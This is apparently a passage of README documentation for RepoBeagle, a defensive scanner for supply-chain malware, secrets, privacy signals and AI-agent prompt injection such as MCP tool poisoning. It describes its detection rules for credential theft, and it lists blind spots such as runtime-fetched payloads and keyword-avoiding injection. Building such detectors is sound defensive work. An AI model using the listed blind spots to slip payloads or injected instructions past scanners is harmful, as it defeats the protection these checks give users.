| tests/test_toolchain.py (scanner pins, drift detection, lock/constraints consistency) | pass |
| tests/test_explain.py (verdict arithmetic per profile, planner transitions, `--write`) | pass |
| tests/test_determinism.py (normalization: order/timings/paths ignored, real changes caught) | pass |
| tests/test_sarif_schema.py (export validates against the vendored OASIS SARIF 2.1.0 schema; purity) | pass |
| tests/test_mcp_interop.py (official MCP SDK: initialize, schemas, scan_repo, explain_report, invalid args, unknown tool) | pass |
| tests/test_capabilities.py (empty/doc-only/archive-only repos, doc/test collapsing, trace hook, `map --ref`) | pass |
| tests/test_coverage.py (accounting arithmetic, skip reasons, language blind spots, the 20-file/60% decision) | pass |
| tests/test_web.py (web mode, redirects with final URL, asset failures as notes, 2 MB cap, privacy-only) | pass |
| tests/test_refs.py (tag/branch/commit refs, unknown ref, ref+since, map --ref, rescan image choice) | pass |
| tests/test_scope.py (deleted-only diff, renames, context files, empty diff, badge/MCP scope surfacing) | pass |
| tests/test_remediation.py (rule-id lookup, coverage audit, wording rules, Markdown/SARIF surfacing) | pass |
| tests/test_card.py (card field derivation from a report, auto recommendations, no-browser degradation, render) | pass |
| tests/test_osv.py (missing DB note, freshness policy, corrupt zip, verify warning) | pass |
| tests/test_packaging.py (console script, wheel data files, packaged rules/version fallback, installer OS support) | pass |
| tests/test_fix.py (dry-run immutability, action pinning, write-all rewrite, idempotence, re-scan improvement) | pass |
| tests/test_head.py (local triage, mocked contents API, cache/TTL, token, rate-limit notes, markdown card) | pass |
| tests/test_suppressions.py (grammar, expiry re-activation and warnings, meta.suppressions, `ignore` add/update/list/validate) | pass |
| tests/test_policy.py (strict waiver schema, policy suppression/expiry, badge label, cosign signing/verification and digest binding) | pass |
| tests/test_watch.py (subscription validation, one signed webhook/Slack event per transition, same-SHA dedupe, JSON/RSS feeds, unsubscribe, SSRF guard) | pass |
| tests/test_init_html.py (`init` template/shields/idempotence/--force/remote slug, HTML escaping and self-containment) | pass |
| tests/fixtures/control-vuln (`flask==2.0.0`), used by the cached offline-OSV CI/nightly scan | vulnerable dependency from the local DB |
| tests/test_markdown_snapshot.py (PR-comment snapshot, pipe/newline escaping, suppression, truncation) | pass |
| tests/test_rule_fixtures.py (positive fixture fires every declared rule; control-clean fires none) | pass |
| tests/test_fuzz.py (bounded Hypothesis targets: `decode_tags`, `redact_pii`, `check_unicode`, `check_markdown_hidden`) | pass |
| psf/requests, tj/commander.js | GREEN/YELLOW |
| invariantlabs-ai/mcp-injection-experiments | RED (MCP tool poisoning / exfil instructions) |
| juice-shop/juice-shop | YELLOW (control: intentionally vulnerable code, not malicious) |
| DataDog/malicious-software-packages-dataset | YELLOW: about 29.7k malware-sample zips are listed via ls-tree and flagged as uninspectable. They are never downloaded or extracted. |

## Toolchain pins and reproducibility
The image installs exactly what `constraints.txt` pins, through `requirements.lock`: a universal `uv` lock carrying a SHA-256 for every wheel of every transitive dependency of semgrep, guarddog and bandit. `Dockerfile` installs it with `pip install --require-hashes`, so a weekly rebuild cannot resolve a newer dependency tree than the reviewed one. gitleaks is a release tarball pinned by `ARG GITLEAKS_VERSION` in the same `Dockerfile` and verified against `checksums.txt`; the base image is pinned by multi-arch digest. A report records what actually ran in `meta.tools`; `verify` warns when a stored report's scanner versions differ from these pins, and the `toolchain` workflow rebuilds the image and fails if `meta.tools` disagrees with the pins or changes between two runs of one build.

To bump a scanner, do all of this in one PR:

1. Update the version in `constraints.txt` (pip scanners) or `ARG GITLEAKS_VERSION` (gitleaks), and the matching `install.sh`/`checksums.txt` lines for downloaded artifacts.
2. Regenerate the lock:
   ```bash
   uv pip compile --universal --generate-hashes --python-version 3.14 \
     --no-header --no-annotate --no-emit-index-url constraints.txt -o requirements.lock
   ```
   Some native dependencies (pygit2, yara-python) publish no wheels yet for every Python
   release; the `Dockerfile` build stage compiles those from the hashed sdists, and only
   the resulting wheels reach the final image.
   ```
3. `./install.sh --build-local`, then scan `tests/fixtures/trap-npm`: it must stay RED and `meta.tools` must name the new versions.
4. Bump `VERSION` and push the tag; `image.yml` builds amd64+arm64, signs the image and publishes it.

## Determinism
The same commit, scanned offline by the same image digest, produces the same normalized report core: findings (`tool`, `severity`, `rule`, `file`, `line`, `title`, `meaning`, `snippet`, suppression state, `remediation`), the scanner versions, capabilities and coverage, sorted by a total key and hashed with SHA-256. **Not** part of the comparison: timings, the scan target path, dict/list insertion order, and the host-side OSV/GitHub-trust stages (network, they change by day). This is what makes a signed report meaningful: `arch.yml` builds the image for amd64 and arm64, scans `tests/fixtures/trap-privacy` on both, and fails unless the normalized core and `meta.tools` are equal; `verify --rescan` re-scans the report's pinned commit with your install (offline stages only) and exits 3 when the core differs. A reordering is ignored by design, and `tests/test_determinism.py` proves the comparison stays order-insensitive while still catching field changes, added/removed findings and toolchain bumps.

Scope: the guarantee covers the offline scanner stages on one commit and one image digest. It does not cover osv.dev or the GitHub trust API (network), a different commit/ref than the one recorded, or `--verify-deps` (it downloads dependency packages).

**Comparability and the image caveat.** Two reports are comparable when `meta.commit` (or the pinned `meta.ref`→`meta.commit`) and the image digest/`meta.tools` are the same; that is what makes `verify --rescan` meaningful. `--rescan` re-scans `meta.scanned_sha` with the report's own `meta.image_ref` when the workflow recorded it — and warns if the locally resolved digest differs from `meta.image_digest` — otherwise it uses this install's image and says so explicitly. A tag can be republished to a different digest, so the digest is the anchor: reports record `meta.image_digest`, and `image_digest: unavailable` (local builds) means the tag is all you have.

## What it catches, and what it doesn't
**Catches**: obvious install-time payloads, credential theft patterns, hidden or invisible agent instructions, MCP tool poisoning, over-privileged agent configs, committed secrets (opt-in `--secrets` or the pre-commit hook), known-vulnerable or known-malicious dependencies, obfuscated loaders, dangerous C APIs, weak Go crypto or injectable SQL built by concatenation, and **model-weight metadata**: chat templates and embedded metadata inside GGUF/safetensors/ONNX headers (system-message injection, hidden Unicode, or a shell command the model is told to print), safetensors structure, tensor names and shard indexes, and the `auto_map` code path, read without downloading the weights. Also flags **telemetry and trackers** (analytics, session replay, ad pixels, crash reporting, APM/OTEL, dev-tool and transitive dependency telemetry) and **privacy signals** (device fingerprinting, Android/browser-extension/macOS permissions, plaintext endpoints, cookie flags, IP logging, PII in logs/source, tracking parameters, consent managers, Do-Not-Track handling, iOS/macOS privacy manifests, missing privacy policy) so you know what a repo reports, to whom, and whether it documents an opt-out.

**Misses**:
- Well-obfuscated or novel logic, and payloads fetched at runtime from innocent-looking URLs.
- Malicious code inside binaries, and inside archives that sit *in* a repo (flagged, not expanded; pass the archive as the target or use `--release-assets` to inspect it). Anything in git history older than the shallow clone.
- The tensor payloads inside model weights: only the bounded header/metadata prefix is read, so a header can be audited but a weight file cannot be diffed or proven bit-exact from the scan.
- Submodule *content*, which is not fetched: only `.gitmodules` is inspected (branch refs, host, uninspected count), so their code is not scanned.
- Clever natural-language injection that avoids the keywords (the optional AI review helps here).

Static analysis can't prove a repo is safe.

**False positives**: security tools and test suites can trigger credential and secret rules. Test and docs paths are downgraded, but YELLOW on big honest repos is normal. Specific context is now taken into account: comments that only mention a sensitive path are ignored; reading the repo's own `.env` is low (medium only next to a network call) while `.ssh`, wallets, cookies and cloud creds stay high/critical; a credential read near a network call is critical only when bounded local dataflow (up to 30 lines through assignments, including multiline reads and aliases; reassignment clears taint) reaches a sink, otherwise it is a medium review finding; `.github/` issue/PR template comments are info; module-scope network detection skips `import`/`from`/`export` lines; `.env` in a comment no longer triggers the credential rule. Upload caps require a configured value in an upload/body context: disabled (`None`/`null`/`false`/`0`) and unrelated limits (redirect, pagination, UI, dependency automation) do not count as a cap.

## Safety program additions (T16–T29)

- **Verified ecosystems**: `repobeagle get npm://pkg@1.0.0`, `pypi://pkg==1.0.0`, `cargo://crate@1.0.0`, `oci://registry/repo@sha256:...` and `hf://`/`modelscope://`/`openface://` resolve immutable identities, verify digests/sizes and stage into private quarantine. OCI supports platform manifest/index selection, layer whiteouts, package/ELF inventory, signatures/attestations reporting and exact offline layout export (`--oci-layout DIR`); containers are never started.
- **Enforced runners**: `repobeagle run -- npx/pipx/uvx/cargo install/...` binds only sealed offline artifacts or prepared private environments, preserves argument boundaries/versions, rejects ambiguous invocations, disables fresh resolution and refuses to fall back to the original floating command. `--repo` is advisory only for unrelated arbitrary commands. Optional isolated observation is separate: `repobeagle inspect <dir> --isolated` requires a pinned image digest and gVisor/VM runtime with egress denied; `--trace` now uses `--network none`, read-only host inputs and a trusted stderr capture channel.
- **Incremental cache and adaptive scheduler**: per-file immutable facts, path-sensitive facts and reverse dependencies reuse unchanged work (for example 49,988 of 50,000 files after 12 edits), with local-only hit/miss/bytes-avoided stats. Batch/tools use an adaptive scheduler with CPU/disk/per-origin network queues, memory-pressure reduction, bounded retries, request coalescing, deadline cancellation and stable order.
- **Signed receipts and offline verification**: `repobeagle receipt issue/show/export/verify --offline` uses a distinct canonical Ed25519 receipt payload plus separate bundle, pinned local trust roots, rotation/revocation, expiry, policy/parser compatibility and mutable-file rehashing. Offline verification never installs cosign or touches the network. Canonical test vector: `docs/receipt-test-vectors.json`.
- **Private local inventory**: `repobeagle inventory list/show/history/dependencies/import/forget/prune` stores shared digest fact sets, logical versions and per-copy verification in a private SQLite state database (`$XDG_STATE_HOME/repobeagle`, macOS `~/Library/Application Support/Repobeagle`). `history` returns a local timeline of reassessments, jobs and location moves (newest first; `--artifact`, `--since`, `--limit`); `dependencies` returns registered dependency edges with a stable monitoring digest. `status` summarizes dependency counts by ecosystem. `forget` removes records only; staged blob purge requires `--purge-staged --yes` and reference checks; `--redacted` exports omit private paths.
- **Reassessment and local watch**: `repobeagle recheck --all|--since|--id --offline --dry-run` evaluates signed intelligence snapshots with rollback protection, offline grace and deduplicated alerts; `repobeagle local-watch` is a foreground loop with `--once`, interval/jitter, bounded retries, cancellation and persisted next-run state. It never installs a daemon; scheduler snippets are opt-in (`--print-scheduler`). Each successful cycle records the dependency-set digest and appends a bounded local cycle history (`state.history`, last 50 entries); a changed dependency set creates a `dependency_change` alert with added/removed edges. Default output is local; external notifications require explicit boolean `true` for both `notifications_enabled` and `authorized` (truthy strings/numbers are rejected), an allowlisted public HTTPS destination and an explicit `adapter`: `webhook` (JSON body, optional HMAC-SHA256 `X-Repobeagle-Signature` with `secret`), `slack` (`hooks.slack.com` text payload) or `discord` (`discord.com/api/webhooks/...` content payload). HTTP redirects are refused; delivery notes and validation results redact destination paths/queries to `scheme://host/…` and report exception types only (never raw URLs/tokens). Outbound payloads are bounded and strip local paths; tests exercise adapters with injected mock senders and no network.
- **Organization policy bundles**: signed, versioned bundles with issuer, audience/platform/project/tenant scope, validity, minimum scanner/ruleset, approved registries, signer identities, action requirements, permitted exception issuers and maximum exception lifetime. Trust roots must live outside scanned targets; per-tenant caches track last acceptable policy, rotation/revocation/rollback and explicit freshness/offline grace; missing mandatory policy holds actions (`INSUFFICIENT`, `POLICY_MISSING`). CLI (`scan/get/head/gate/batch/org/audit/serve/app/index`), MCP read-only tools and `run` share the same decision contract; MCP `evaluate` returns decision/digest/scope/remediation and state-changing tools require independent caller authorization.
- **Browser extension (gated)**: `extension/` is a minimal Manifest V3 popup that only opens a user-entered loopback RepoBeagle report URL (`127.0.0.1`, `localhost`, `[::1]`). It has no content scripts, background worker, host permissions, page access or network calls; it stores only the last local URL via `storage` and requires an explicit click. Hosted/remote URLs, automatic page scanning and in-page badges remain unsupported and gated. See `extension/README.md`.
- **Limitations**: static analysis cannot prove safety; runtime/obfuscated payloads, binary/weight tensor contents, live registries/providers, real Docker/gVisor/VM runs and external notification delivery were not exercised in this environment (deterministic fakes/fixtures were). Direct CLI actions outside RepoBeagle cannot be intercepted without opt-in wrappers. Full matrices, migration/rollback steps, storage/network/privacy details and troubleshooting are in [`docs/safety-release-notes.md`](docs/safety-release-notes.md).

## Optional action judge

The [SafeAgents](https://github.com/huggingface/safeagents) judge pattern applies
here to a single scan action. RepoBeagle does not intercept live tool calls.
Use an OpenAI-compatible Chat Completions endpoint you control. For example, with
a model already served locally, replace `your-model` with its configured name.

```sh
BEAGLE_JUDGE_URL=http://127.0.0.1:8000/v1 BEAGLE_JUDGE_MODEL=your-model \
  python3 -m repobeagle scan tests/fixtures/trap-supply --consumer --action open \
  --judge --no-osv --no-trust --no-docker --json report.json
```

- The flag replaces the two `BEAGLE_LLM_URL` passes for this scan. Without the
  flag, setting a judge URL has no effect. `--ai-demote` cannot be combined with it.
- Only a requested REVIEW with active low or higher signals reaches the model.
  It gets scanner-owned static vocabulary only: the action category and meaning
  (which describe the intended action and explicitly note that REVIEW means
  safeguards may not be established), plus up to 32 groups of severity, registered
  rule ID, static category, registry meaning and count. Unknown action/rule IDs
  collapse to static `other` entries. Raw commands, paths, input, finding text and
  secrets are never sent. The model cannot inspect code or establish whether a
  finding is real.
- The only accepted answers are `{"decision":"block"}` and `{"decision":"review"}`.
  A block adds `JUDGE_BLOCK` and exits 2. A review, timeout or invalid reply retains
  REVIEW (normally exit 1). The risk color and other action decisions stay intact;
  the judge only escalates REVIEW and never authorizes an action. Check `meta.judge`
  for the original outcome, status and submitted evidence. Scanner cache hits still
  get a fresh judgment. Verification rescans compare static findings only.
- Set `BEAGLE_JUDGE_KEY` for bearer authentication. HTTPS is required outside
  loopback. Redirects are refused. The model defaults to `local` and the socket
  timeout to 15 seconds (`BEAGLE_JUDGE_TIMEOUT`, 1–120). `BEAGLE_JUDGE_FORMAT` is
  unset/empty by default; `BEAGLE_JUDGE_FORMAT=vllm` opts in to sending the validated
  vLLM `structured_outputs` regex `\{"decision":"(review|block)"\}`. Other values
  are rejected. Invalid configuration exits 4. No model is downloaded or started.
- `repobeagle judge-bench [--json FILE] [--repeats N]` runs the reproducible balanced
  labeled benchmark: 6 block and 6 review cases across all supported actions,
  including 4 contrasting-action pairs with identical signals and opposite labels,
  plus same-action opposite-label controls with clearly different signals (for
  example `load` with `import-time-network` + `vendor-pii` versus `privacy-doc`
  only), and unsupported cases reported separately and excluded from metrics. It
  reports `false_blocks`, `missed_blocks`, `correct_blocks`, `correct_reviews`,
  `invalid`, `unavailable`, `skipped`, `unsupported`, contrast/same-action pairs
  and latency. `labeled_latency_ms` excludes skipped cases; the CLI prints that
  labeled latency. Offline is the default and uses a deterministic reference policy
  over the same static vocabulary to validate protocol/context plumbing (not a
  model-quality claim). A real endpoint is used only with explicit `--live` (using
  `BEAGLE_JUDGE_URL`) or `--url URL`; `--url` implies live. `BEAGLE_JUDGE_FORMAT`
  applies to live runs. Live metrics measure agreement with this synthetic balanced
  label set only. `--repeats` must be positive (0 is rejected).
